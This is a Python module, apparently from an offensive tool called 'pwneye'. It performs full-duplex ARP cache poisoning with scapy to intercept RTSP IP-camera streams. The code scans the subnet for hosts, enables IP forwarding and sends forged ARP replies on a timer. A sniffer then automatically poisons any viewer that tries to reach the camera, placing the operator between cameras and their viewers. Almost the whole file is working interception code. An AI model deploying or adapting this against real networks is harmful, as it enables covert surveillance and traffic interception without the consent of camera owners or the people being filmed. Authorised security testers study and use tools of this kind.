from __future__ import annotations

import ipaddress
import os
import re
import socket
import subprocess
import sys
import threading
import time

from dataclasses import dataclass
from typing import Callable, Iterable

from scapy.all import ARP, AsyncSniffer, Ether, get_if_hwaddr, sendp, srp, srp1

from pwneye.core.network import interfaces as netifaces


class ArpError(RuntimeError):
    """Raised when ARP interception cannot be prepared or performed."""


@dataclass(frozen=True)
class ArpInterface:
    name: str
    ipv4: str
    prefixlen: int
    mac: str
    subnet: ipaddress.IPv4Network


@dataclass(frozen=True)
class ArpPoisonEntry:
    interface: str
    target_ip: str
    target_mac: str
    claimed_ip: str
    claimed_mac: str


@dataclass(frozen=True)
class ForwardingState:
    platform: str
    previous: str


def check_privileges() -> None:
    """
    Verify that the process has permission to craft raw ARP packets.
    """
    if sys.platform.startswith("win") or sys.platform not in ("darwin", "linux", "linux2"):
        raise ArpError(f"RTSP interception is not supported on this platform ({sys.platform})")

    if hasattr(os, "geteuid") and os.geteuid() != 0:
        raise ArpError(
            "RTSP interception requires root privileges (CAP_NET_RAW); run pwneye with sudo"
        )


def resolve_ipv4(value: str) -> str:
    """
    Resolve an IP address or hostname to a single IPv4 address.
    """
    candidate = str(value).strip()
    try:
        return str(ipaddress.IPv4Address(candidate))
    except ValueError:
        pass

    try:
        infos = socket.getaddrinfo(candidate, None, socket.AF_INET, socket.SOCK_STREAM)
    except socket.gaierror as exc:
        raise ArpError(f"Unable to resolve IPv4 address for {candidate}") from exc

    addresses = []
    for info in infos:
        address = info[4][0]
        if address not in addresses:
            addresses.append(address)

    if not addresses:
        raise ArpError(f"Unable to resolve IPv4 address for {candidate}")

    return addresses[0]


def _get_mac_address(name: str) -> str | None:
    try:
        mac = get_if_hwaddr(name)
        if _is_usable_mac(mac):
            return mac.lower()
    except Exception:
        pass

    # Fallback for platforms where Scapy cannot read the hardware address.
    try:
        if sys.platform == "darwin":
            output = subprocess.check_output(
                ["ifconfig", name], text=True, stderr=subprocess.DEVNULL
            )
            match = re.search(r"\bether\s+([0-9a-fA-F:]{17})", output)
            if match and _is_usable_mac(match.group(1)):
                return match.group(1).lower()

        if sys.platform.startswith("linux"):
            path = f"/sys/class/net/{name}/address"
            with open(path, "r", encoding="utf-8") as handle:
                mac = handle.read().strip()
            if _is_usable_mac(mac):
                return mac.lower()
    except Exception:
        pass

    return None


def _normalize_mac(value: str | None) -> str | None:
    if not value:
        return None
    parts = value.strip().split(":")
    if len(parts) != 6:
        return None
    try:
        normalized = ":".join(f"{int(part, 16):02x}" for part in parts)
    except ValueError:
        return None
    if not _is_usable_mac(normalized):
        return None
    return normalized


def _is_usable_mac(value: str | None) -> bool:
    if not value:
        return False
    normalized = value.strip().lower()
    return bool(re.fullmatch(r"[0-9a-f]{2}(?::[0-9a-f]{2}){5}", normalized)) and normalized != "00:00:00:00:00:00"


def lookup_neighbor_mac(ip: str, interface_name: str | None = None) -> str | None:
    """
    Look up an IPv4 neighbor MAC in the operating system ARP/neighbor cache.
    """
    if sys.platform == "darwin":
        try:
            result = subprocess.run(
                ["arp", "-an"],
                capture_output=True,
                text=True,
                timeout=2,
                check=False,
            )
        except (OSError, subprocess.TimeoutExpired):
            return None

        for line in result.stdout.splitlines():
            match = re.search(
                r"\((?P<ip>[0-9.]+)\)\s+at\s+(?P<mac>[0-9a-fA-F:]+)(?P<rest>.*)",
                line,
            )
            if match is None or match.group("ip") != ip:
                continue
            if interface_name and " on " in match.group("rest"):
                if f" on {interface_name}" not in match.group("rest"):
                    continue
            normalized = _normalize_mac(match.group("mac"))
            if normalized:
                return normalized
        return None

    if sys.platform.startswith("linux"):
        try:
            with open("/proc/net/arp", "r", encoding="utf-8") as handle:
                lines = handle.read().splitlines()
        except OSError:
            return None

        for line in lines[1:]:
            columns = line.split()
            if len(columns) < 6 or columns[0] != ip:
                continue
            try:
                flags = int(columns[2], 16)
            except ValueError:
                continue
            if not (flags & 0x2):
                continue
            if interface_name and columns[5] != interface_name:
                continue
            normalized = _normalize_mac(columns[3])
            if normalized:
                return normalized
        return None

    return None


def _build_interface(selection: netifaces.InterfaceSelection) -> ArpInterface:
    if not selection.ipv4:
        raise ArpError(f"Unable to resolve the IPv4 address for interface {selection.name}")

    if selection.prefixlen is None:
        raise ArpError(
            f"Unable to resolve the IPv4 subnet for interface {selection.name}"
        )

    try:
        subnet = ipaddress.IPv4Interface(
            f"{selection.ipv4}/{selection.prefixlen}"
        ).network
    except ValueError as exc:
        raise ArpError(
            f"Invalid network configuration for interface {selection.name}"
        ) from exc

    mac = _get_mac_address(selection.name)
    if mac is None:
        raise ArpError(
            f"Unable to resolve the MAC address for interface {selection.name}"
        )

    return ArpInterface(
        name=selection.name,
        ipv4=selection.ipv4,
        prefixlen=selection.prefixlen,
        mac=mac,
        subnet=subnet,
    )


def resolve_interfaces(
    interface_arg: str | None,
    target_ip: str,
) -> list[ArpInterface]:
    """
    Resolve the network interface(s) to use for ARP interception.

    With "all", every configured interface whose subnet contains the target is
    returned. With no value, the interface whose subnet contains the target is
    preferred, falling back to the default outbound interface.
    """
    target = ipaddress.IPv4Address(target_ip)

    if interface_arg and str(interface_arg).strip().lower() == "all":
        selections = netifaces.list_discovery_interfaces()
        if not selections:
            raise ArpError("No configured IPv4 network interfaces are available")
        interfaces = []
        for selection in selections:
            try:
                interface = _build_interface(selection)
            except ArpError:
                continue
            if target in interface.subnet:
                interfaces.append(interface)
        if not interfaces:
            raise ArpError(
                f"The target {target} is not on-link on any configured IPv4 interface"
            )
        return interfaces

    if interface_arg:
        selection = netifaces.resolve_interface_selection(str(interface_arg))
        if selection.ipv4 is None:
            raise ArpError(
                f"Unable to resolve the IPv4 address for network interface {interface_arg}"
            )
        interface = _build_interface(selection)
        if target not in interface.subnet:
            raise ArpError(
                f"The target {target} is not on-link on interface {interface.name}"
            )
        return [interface]

    selections = netifaces.list_discovery_interfaces()
    for selection in selections:
        try:
            interface = _build_interface(selection)
        except ArpError:
            continue
        if target in interface.subnet:
            return [interface]

    default = netifaces.get_default_interface()
    if default.ipv4 is None:
        raise ArpError("Unable to determine a default IPv4 network interface")
    try:
        interface = _build_interface(default)
    except ArpError as exc:
        raise ArpError(str(exc)) from exc
    if target not in interface.subnet:
        raise ArpError(
            f"The target {target} is not on-link on interface {interface.name}"
        )
    return [interface]


def find_interface_for_ip(
    interfaces: Iterable[ArpInterface],
    ip: str,
) -> ArpInterface | None:
    address = ipaddress.IPv4Address(ip)
    for interface in interfaces:
        if address in interface.subnet:
            return interface
    return None


def discover_hosts(
    interface: ArpInterface,
    timeout: float = 1.5,
) -> dict[str, str]:
    """
    Discover live IPv4 hosts on an interface subnet using ARP requests.
    """
    try:
        answered, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=str(interface.subnet)),
            iface=interface.name,
            timeout=timeout,
            verbose=False,
        )
    except Exception as exc:
        raise ArpError(
            f"ARP scan failed on interface {interface.name}: {exc}"
        ) from exc

    hosts: dict[str, str] = {}
    for _, response in answered:
        arp_layer = response.getlayer(ARP)
        ether_layer = response.getlayer(Ether)
        if arp_layer is None:
            continue

        host_ip = str(arp_layer.psrc)
        host_mac = str(getattr(ether_layer, "src", "") or getattr(arp_layer, "hwsrc", "")).lower()
        if not _is_usable_mac(host_mac):
            continue
        if host_ip == interface.ipv4 or host_mac == interface.mac.lower():
            continue

        hosts[host_ip] = host_mac

    return hosts


def resolve_mac(
    interface: ArpInterface,
    ip: str,
    timeout: float = 1.5,
    attempts: int = 3,
) -> str:
    """
    Resolve the MAC address associated with an IPv4 address on a local subnet.
    """
    if ip == interface.ipv4:
        return interface.mac

    cached = lookup_neighbor_mac(ip, interface.name)
    if cached:
        return cached

    for attempt in range(max(1, attempts)):
        try:
            response = srp1(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                iface=interface.name,
                timeout=timeout,
                verbose=False,
            )
        except Exception as exc:
            if attempt == attempts - 1:
                raise ArpError(
                    f"Unable to resolve the MAC address for {ip} on {interface.name}: {exc}"
                ) from exc
            response = None

        if response is not None:
            arp_layer = response.getlayer(ARP)
            ether_layer = response.getlayer(Ether)
            mac = str(
                getattr(ether_layer, "src", "") or getattr(arp_layer, "hwsrc", "")
            ).lower()
            normalized = _normalize_mac(mac)
            if normalized:
                return normalized

    # One last cache check in case another process populated the neighbor table
    # while the probes were in flight.
    cached = lookup_neighbor_mac(ip, interface.name)
    if cached:
        return cached

    raise ArpError(f"Unable to resolve the MAC address for {ip} on {interface.name}")


def enable_ip_forwarding() -> ForwardingState:
    """
    Enable IPv4 forwarding and return the previous state for restoration.
    """
    if sys.platform == "darwin":
        try:
            result = subprocess.run(
                ["sysctl", "-n", "net.inet.ip.forwarding"],
                capture_output=True,
                text=True,
                check=True,
            )
            previous = result.stdout.strip() or "0"
            if previous != "1":
                subprocess.run(
                    ["sysctl", "-w", "net.inet.ip.forwarding=1"],
                    capture_output=True,
                    text=True,
                    check=True,
                )
        except (OSError, subprocess.CalledProcessError) as exc:
            raise ArpError("Unable to enable IPv4 forwarding via sysctl") from exc
        return ForwardingState(platform="darwin", previous=previous)

    if sys.platform.startswith("linux"):
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, "r", encoding="utf-8") as handle:
                previous = handle.read().strip() or "0"
            if previous != "1":
                with open(path, "w", encoding="utf-8") as handle:
                    handle.write("1\n")
        except OSError as exc:
            raise ArpError("Unable to enable IPv4 forwarding via /proc") from exc
        return ForwardingState(platform="linux", previous=previous)

    raise ArpError(f"IPv4 forwarding control is not supported on {sys.platform}")


def restore_ip_forwarding(state: ForwardingState | None) -> None:
    if state is None or state.previous == "1":
        return

    try:
        if state.platform == "darwin":
            subprocess.run(
                ["sysctl", "-w", f"net.inet.ip.forwarding={state.previous}"],
                capture_output=True,
                text=True,
                check=False,
            )
        elif state.platform == "linux":
            with open("/proc/sys/net/ipv4/ip_forward", "w", encoding="utf-8") as handle:
                handle.write(f"{state.previous}\n")
    except OSError:
        pass


class ArpSpoofer:
    """
    Full-duplex ARP cache poisoning with periodic refresh and guaranteed restore.
    """

    def __init__(
        self,
        interfaces: Iterable[ArpInterface],
        *,
        refresh_interval: float = 1.0,
        on_new_host: Callable[[str, str], None] | None = None,
    ) -> None:
        self.interfaces = list(interfaces)
        if not self.interfaces:
            raise ArpError("No interfaces were provided for ARP spoofing")
        self._by_name = {interface.name: interface for interface in self.interfaces}
        self.refresh_interval = max(0.1, float(refresh_interval))
        self.on_new_host = on_new_host
        self._lock = threading.RLock()
        self._entries: set[ArpPoisonEntry] = set()
        self._known_macs: dict[str, str] = {}
        self._stop_event = threading.Event()
        self._thread: threading.Thread | None = None
        self._watcher: AsyncSniffer | None = None
        self._watch_camera_ip: str | None = None
        self._watch_camera_mac: str | None = None
        self._watch_viewer_ip: str | None = None
        self._watch_viewer_mac: str | None = None
        self._last_error: str | None = None

    @property
    def interface_names(self) -> list[str]:
        return [interface.name for interface in self.interfaces]

    @property
    def last_error(self) -> str | None:
        with self._lock:
            return self._last_error

    def interface_for(self, ip: str) -> ArpInterface | None:
        return find_interface_for_ip(self.interfaces, ip)

    def _remember_entries(self, entries: Iterable[ArpPoisonEntry]) -> None:
        for entry in entries:
            if _is_usable_mac(entry.target_mac):
                self._known_macs[entry.target_ip] = entry.target_mac.lower()
            if _is_usable_mac(entry.claimed_mac):
                self._known_macs[entry.claimed_ip] = entry.claimed_mac.lower()

    def set_entries(self, entries: Iterable[ArpPoisonEntry]) -> None:
        new_entries = set(entries)
        with self._lock:
            old_entries = set(self._entries)
            self._entries = new_entries
            self._remember_entries(new_entries)
        removed = old_entries - new_entries
        if removed:
            self._restore_entries(removed, repeats=4)
        if new_entries:
            self._send_entries(new_entries)

    def add_entries(self, entries: Iterable[ArpPoisonEntry], *, send: bool = True) -> list[ArpPoisonEntry]:
        added: list[ArpPoisonEntry] = []
        with self._lock:
            for entry in entries:
                self._remember_entries([entry])
                if entry not in self._entries:
                    self._entries.add(entry)
                    added.append(entry)
        if send and added:
            self._send_entries(added)
        return added

    def start(self) -> None:
        if self._thread is not None and self._thread.is_alive():
            return
        self._stop_event.clear()
        self._send_entries(self.snapshot())
        self._thread = threading.Thread(target=self._refresh_loop, name="pwneye-arp-spoofer", daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread is not None:
            self._thread.join(timeout=2.0)
            self._thread = None
        self.stop_watcher()

    def snapshot(self) -> list[ArpPoisonEntry]:
        with self._lock:
            return list(self._entries)

    def start_watcher(
        self,
        camera_ip: str,
        camera_mac: str,
        *,
        viewer_ip: str | None = None,
        viewer_mac: str | None = None,
    ) -> None:
        """
        Answer ARP requests for the camera and poison newly observed viewers.
        """
        self._watch_camera_ip = camera_ip
        self._watch_camera_mac = camera_mac
        self._watch_viewer_ip = viewer_ip
        self._watch_viewer_mac = viewer_mac
        if self._watcher is not None:
            return

        interface = self.interface_for(camera_ip)
        if interface is None:
            return

        try:
            self._watcher = AsyncSniffer(
                iface=interface.name,
                filter="arp",
                prn=self._handle_arp_packet,
                store=False,
            )
            self._watcher.start()
        except Exception as exc:
            self._watcher = None
            raise ArpError(f"Unable to watch ARP traffic on {interface.name}: {exc}") from exc

    def stop_watcher(self) -> None:
        self._watch_camera_ip = None
        self._watch_camera_mac = None
        self._watch_viewer_ip = None
        self._watch_viewer_mac = None
        watcher = self._watcher
        self._watcher = None
        if watcher is not None:
            try:
                watcher.stop()
            except Exception:
                pass

    def restore_all(self) -> None:
        self.stop()
        entries = self.snapshot()
        if entries:
            self._restore_entries(entries, repeats=5)
        with self._lock:
            self._entries.clear()

    def _refresh_loop(self) -> None:
        while not self._stop_event.wait(self.refresh_interval):
            self._send_entries(self.snapshot())

    def _send_entries(self, entries: Iterable[ArpPoisonEntry]) -> None:
        for entry in entries:
            self._send_poison(entry)

    def _send_poison(self, entry: ArpPoisonEntry) -> None:
        interface = self._by_name.get(entry.interface)
        if interface is None:
            return
        packet = (
            Ether(src=interface.mac, dst=entry.target_mac)
            / ARP(
                op=2,
                hwsrc=interface.mac,
                psrc=entry.claimed_ip,
                hwdst=entry.target_mac,
                pdst=entry.target_ip,
            )
        )
        try:
            sendp(packet, iface=entry.interface, verbose=False)
        except Exception as exc:
            with self._lock:
                self._last_error = str(exc)

    def _restore_entries(self, entries: Iterable[ArpPoisonEntry], *, repeats: int = 4) -> None:
        for entry in entries:
            interface = self._by_name.get(entry.interface)
            link_source = interface.mac if interface is not None else entry.claimed_mac
            variants = [
                # On Wi-Fi, frames sourced with a MAC that is not associated
                # with the attacker's station can be dropped by the AP. Send
                # the ARP payload with the legitimate hardware address while
                # keeping a valid link-layer source as well.
                Ether(src=link_source, dst=entry.target_mac)
                / ARP(
                    op=2,
                    hwsrc=entry.claimed_mac,
                    psrc=entry.claimed_ip,
                    hwdst=entry.target_mac,
                    pdst=entry.target_ip,
                ),
            ]
            if link_source != entry.claimed_mac:
                variants.append(
                    Ether(src=entry.claimed_mac, dst=entry.target_mac)
                    / ARP(
                        op=2,
                        hwsrc=entry.claimed_mac,
                        psrc=entry.claimed_ip,
                        hwdst=entry.target_mac,
                        pdst=entry.target_ip,
                    )
                )
            for _ in range(max(1, repeats)):
                for packet in variants:
                    try:
                        sendp(packet, iface=entry.interface, verbose=False)
                    except Exception as exc:
                        with self._lock:
                            self._last_error = str(exc)
                time.sleep(0.05)

    def _handle_arp_packet(self, packet) -> None:
        camera_ip = self._watch_camera_ip
        camera_mac = self._watch_camera_mac
        if camera_ip is None or camera_mac is None:
            return
        viewer_ip = self._watch_viewer_ip
        viewer_mac = self._watch_viewer_mac
        try:
            if ARP not in packet:
                return
            arp_layer = packet.getlayer(ARP)
            if arp_layer is None or int(arp_layer.op) != 1:
                return

            requested_ip = str(arp_layer.pdst)
            sender_ip = str(arp_layer.psrc)

            if requested_ip == camera_ip:
                if viewer_ip is not None and sender_ip != viewer_ip:
                    return
                host_ip = sender_ip
                host_mac = (
                    viewer_mac
                    if viewer_ip is not None and host_ip == viewer_ip and viewer_mac
                    else str(getattr(packet.getlayer(Ether), "src", "") or arp_layer.hwsrc).lower()
                )
                if not _is_usable_mac(host_mac) or host_ip in ("", "0.0.0.0"):
                    return

                interface = self.interface_for(host_ip)
                if interface is None or host_ip == interface.ipv4 or host_ip == camera_ip:
                    return

                entries = [
                    ArpPoisonEntry(interface.name, host_ip, host_mac, camera_ip, camera_mac),
                    ArpPoisonEntry(interface.name, camera_ip, camera_mac, host_ip, host_mac),
                ]
            elif (
                viewer_ip is not None
                and viewer_mac is not None
                and requested_ip == viewer_ip
                and sender_ip == camera_ip
            ):
                interface = self.interface_for(camera_ip)
                if interface is None:
                    return
                host_ip = viewer_ip
                host_mac = viewer_mac
                entries = [
                    ArpPoisonEntry(interface.name, viewer_ip, viewer_mac, camera_ip, camera_mac),
                    ArpPoisonEntry(interface.name, camera_ip, camera_mac, viewer_ip, viewer_mac),
                ]
            elif viewer_ip is None and sender_ip == camera_ip:
                # The camera is resolving a local host; answer immediately so
                # camera-to-viewer responses and media keep flowing via us.
                interface = self.interface_for(camera_ip)
                if interface is None or requested_ip in ("", "0.0.0.0", camera_ip):
                    return
                host_ip = requested_ip
                host_mac = self._known_macs.get(host_ip)
                if not host_mac:
                    host_mac = lookup_neighbor_mac(host_ip, interface.name)
                if not host_mac:
                    host_interface = self.interface_for(host_ip)
                    if host_interface is not None:
                        try:
                            host_mac = resolve_mac(host_interface, host_ip, timeout=0.8, attempts=1)
                        except ArpError:
                            host_mac = None
                if not host_mac:
                    return
                self._known_macs[host_ip] = host_mac
                entries = [
                    ArpPoisonEntry(interface.name, host_ip, host_mac, camera_ip, camera_mac),
                    ArpPoisonEntry(interface.name, camera_ip, camera_mac, host_ip, host_mac),
                ]
            else:
                return

            added = self.add_entries(entries, send=True)
            if added:
                self._send_entries(entries)
            if added and self.on_new_host is not None:
                self.on_new_host(host_ip, host_mac)
        except Exception:
            pass


def build_pair_entries(
    interfaces: Iterable[ArpInterface],
    camera_ip: str,
    camera_mac: str,
    viewer_ip: str,
    viewer_mac: str,
) -> list[ArpPoisonEntry]:
    interface = find_interface_for_ip(interfaces, camera_ip)
    if interface is None:
        raise ArpError(f"The target {camera_ip} is not on-link on the selected interface")
    if find_interface_for_ip([interface], viewer_ip) is None:
        raise ArpError(
            f"The viewer {viewer_ip} is not on the same subnet as camera {camera_ip}"
        )
    return [
        ArpPoisonEntry(interface.name, viewer_ip, viewer_mac, camera_ip, camera_mac),
        ArpPoisonEntry(interface.name, camera_ip, camera_mac, viewer_ip, viewer_mac),
    ]


def build_all_viewer_entries(
    interface: ArpInterface,
    camera_ip: str,
    camera_mac: str,
    hosts: dict[str, str],
) -> list[ArpPoisonEntry]:
    entries: list[ArpPoisonEntry] = []
    for host_ip, host_mac in hosts.items():
        if host_ip in (camera_ip, interface.ipv4):
            continue
        if host_mac == camera_mac or host_mac == interface.mac:
            continue
        entries.append(
            ArpPoisonEntry(interface.name, host_ip, host_mac, camera_ip, camera_mac)
        )
        entries.append(
            ArpPoisonEntry(interface.name, camera_ip, camera_mac, host_ip, host_mac)
        )
    return entries
